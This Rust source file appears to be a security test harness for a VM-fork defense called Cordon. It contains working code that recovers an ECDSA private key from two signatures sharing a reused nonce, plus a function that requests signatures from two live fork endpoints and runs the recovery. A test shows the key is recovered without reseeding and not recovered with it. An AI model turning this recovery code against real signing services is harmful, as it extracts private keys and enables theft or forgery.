use anyhow::{bail, Result};
use k256::elliptic_curve::ops::Reduce;
use k256::elliptic_curve::sec1::ToEncodedPoint;
use k256::{ProjectivePoint, Scalar, U256};
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct EcdsaSignature {
    pub r: String,
    pub s: String,
    pub z: String,
    pub pubkey: String,
    #[serde(default)]
    pub reseeded: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RecoveryOutcome {
    pub nonce_reused: bool,
    pub recovered_private_key_hex: Option<String>,
    pub pubkey_verified: bool,
}

fn parse_scalar_hex(h: &str) -> Result<Scalar> {
    let raw = hex::decode(h)?;
    if raw.len() != 32 {
        bail!("expected 32-byte scalar hex, got {} bytes", raw.len());
    }
    let mut arr = [0u8; 32];
    arr.copy_from_slice(&raw);
    Ok(<Scalar as Reduce<U256>>::reduce_bytes(&arr.into()))
}

/// Attempt live ECDSA private-key recovery from two signatures on distinct messages.
///
/// If both forks reused nonce `k` (so `r1 == r2` and `z1 != z2`, `s1 != s2`):
///   k = (z1 - z2) * (s1 - s2)^-1 mod n
///   d = (s1 * k - z1) * r^-1 mod n
/// Verifies `(d * G) == pubkey`.
pub fn attempt_key_recovery(
    sig1: &EcdsaSignature,
    sig2: &EcdsaSignature,
) -> Result<RecoveryOutcome> {
    if sig1.r != sig2.r {
        return Ok(RecoveryOutcome {
            nonce_reused: false,
            recovered_private_key_hex: None,
            pubkey_verified: false,
        });
    }

    let r = parse_scalar_hex(&sig1.r)?;
    let s1 = parse_scalar_hex(&sig1.s)?;
    let s2 = parse_scalar_hex(&sig2.s)?;
    let z1 = parse_scalar_hex(&sig1.z)?;
    let z2 = parse_scalar_hex(&sig2.z)?;

    let s_diff = s1 - s2;
    let Some(s_diff_inv) = Option::<Scalar>::from(s_diff.invert()) else {
        bail!("s1 == s2; messages must be distinct");
    };
    let k = (z1 - z2) * s_diff_inv;

    let Some(r_inv) = Option::<Scalar>::from(r.invert()) else {
        bail!("r == 0");
    };
    let d = (s1 * k - z1) * r_inv;

    let derived_pub = (ProjectivePoint::GENERATOR * d).to_encoded_point(true);
    let derived_pub_hex = hex::encode(derived_pub.as_bytes());
    let pubkey_verified = derived_pub_hex.eq_ignore_ascii_case(&sig1.pubkey);

    Ok(RecoveryOutcome {
        nonce_reused: true,
        recovered_private_key_hex: Some(hex::encode(d.to_bytes())),
        pubkey_verified,
    })
}

pub async fn run_live_ecdsa_attack(fork1_url: &str, fork2_url: &str) -> Result<RecoveryOutcome> {
    let client = reqwest::Client::new();
    let s1: EcdsaSignature = client
        .post(format!("{}/sign", fork1_url.trim_end_matches('/')))
        .json(&serde_json::json!({"message": "cordon-fork-msg-alpha"}))
        .send()
        .await?
        .json()
        .await?;
    let s2: EcdsaSignature = client
        .post(format!("{}/sign", fork2_url.trim_end_matches('/')))
        .json(&serde_json::json!({"message": "cordon-fork-msg-beta"}))
        .send()
        .await?
        .json()
        .await?;

    attempt_key_recovery(&s1, &s2)
}

#[cfg(test)]
mod tests {
    use super::*;
    use k256::SecretKey;
    use rand::rngs::OsRng;
    use rand::{RngCore, SeedableRng};
    use rand_chacha::ChaCha12Rng;
    use sha2::{Digest, Sha256};

    fn sign_with_rng(
        d: Scalar,
        pub_hex: &str,
        rng: &mut ChaCha12Rng,
        msg: &[u8],
    ) -> EcdsaSignature {
        let digest = Sha256::digest(msg);
        let z = <Scalar as Reduce<U256>>::reduce_bytes(&digest);
        let mut kb = [0u8; 32];
        rng.fill_bytes(&mut kb);
        let k = <Scalar as Reduce<U256>>::reduce_bytes(&kb.into());
        let r_pt = (ProjectivePoint::GENERATOR * k).to_encoded_point(false);
        let r = <Scalar as Reduce<U256>>::reduce_bytes(r_pt.x().unwrap());
        let s = k.invert().unwrap() * (z + r * d);
        EcdsaSignature {
            r: hex::encode(r.to_bytes()),
            s: hex::encode(s.to_bytes()),
            z: hex::encode(z.to_bytes()),
            pubkey: pub_hex.to_owned(),
            reseeded: false,
        }
    }

    #[test]
    fn ecdsa_recovery_steals_key_on_cloned_chacha12_and_fails_after_reseed() {
        let sk = SecretKey::random(&mut OsRng);
        let d = *sk.to_nonzero_scalar();
        let d_hex = hex::encode(d.to_bytes());
        let pub_hex = hex::encode(
            (ProjectivePoint::GENERATOR * d)
                .to_encoded_point(true)
                .as_bytes(),
        );

        // Simulate Virtax VM memory fork: exact bit-for-bit clone of ChaCha12Rng state.
        let parent_rng = ChaCha12Rng::from_rng(OsRng).unwrap();
        let mut fork1_rng = parent_rng.clone();
        let mut fork2_rng = parent_rng.clone();

        // Naive fork (no Cordon SIGHUP reseed): exact private key d is recovered!
        let sig1 = sign_with_rng(d, &pub_hex, &mut fork1_rng, b"transfer $10 to Alice");
        let sig2 = sign_with_rng(d, &pub_hex, &mut fork2_rng, b"transfer $10 to Bob");
        let res = attempt_key_recovery(&sig1, &sig2).unwrap();
        assert!(res.nonce_reused);
        assert!(res.pubkey_verified);
        assert_eq!(
            res.recovered_private_key_hex.as_deref(),
            Some(d_hex.as_str())
        );

        // Cordon defense (SIGHUP reseed from OsRng on fork): distinct nonces, recovery fails!
        let mut defended_fork1 = ChaCha12Rng::from_rng(OsRng).unwrap();
        let mut defended_fork2 = ChaCha12Rng::from_rng(OsRng).unwrap();
        let dsig1 = sign_with_rng(d, &pub_hex, &mut defended_fork1, b"transfer $10 to Alice");
        let dsig2 = sign_with_rng(d, &pub_hex, &mut defended_fork2, b"transfer $10 to Bob");
        let defended_res = attempt_key_recovery(&dsig1, &dsig2).unwrap();
        assert!(!defended_res.nonce_reused);
        assert!(!defended_res.pubkey_verified);
        assert_eq!(defended_res.recovered_private_key_hex, None);
    }
}
